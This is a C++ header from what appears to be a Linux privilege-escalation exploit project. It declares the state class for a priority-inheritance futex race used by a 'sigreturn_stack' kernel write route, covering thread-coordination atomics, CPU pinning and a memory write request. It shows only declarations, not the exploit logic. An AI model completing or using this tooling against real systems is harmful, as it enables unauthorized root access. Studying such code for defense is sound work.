#ifndef PI_RACE_H
#define PI_RACE_H

#include "memory/payload_builder.h"
#include "route/route_status.h"
#include "support/native_resource.hpp"

#include <pthread.h>
#include <atomic>
#include <cstdint>

namespace lsprivilege::race {
    /* State for one PI race attempt (sigreturn_stack route). The atomics are
     * public because the route operations read and write them from their hot
     * loops; reset_sigreturn_race() restores every latch before a new attempt
     * and sigreturn_attack_write() owns the thread lifecycle. */
    class PiRace final {
    public:
        PiRace() noexcept = default;
        PiRace(const PiRace &) = delete;
        PiRace &operator=(const PiRace &) = delete;
        ~PiRace() noexcept = default;

        uint32_t wait_futex = 0;
        uint32_t target_futex = 0;
        uint32_t chain_futex = 0;
        std::atomic<int32_t> waiter_ready;
        std::atomic<int32_t> waiter_waiting;
        std::atomic<int32_t> owner_started;
        std::atomic<int32_t> owner_chain_done;
        std::atomic<int32_t> owner_stop;
        std::atomic<int32_t> route_done;
        std::atomic<int32_t> waiter_tid;
        std::atomic<int32_t> consumer_go;
        std::atomic<int32_t> consumer_stop;
        std::atomic<int32_t> consumer_calls;
        std::atomic<int32_t> consumer_success;
        std::atomic<int32_t> consumer_inflight;
        int32_t main_cpu = 0;
        int32_t consumer_cpu = 0;
        uint32_t consumer_delay_usec = 0;
        lsprivilege::support::PthreadOwner waiter_owner;
        lsprivilege::support::PthreadOwner owner_owner;
        lsprivilege::support::PthreadOwner consumer_owner;
        const lsprivilege::memory::WriteRequest *request = nullptr;
        lsprivilege::route::RouteStatus route_status{};
    };
} // namespace lsprivilege::race

#endif
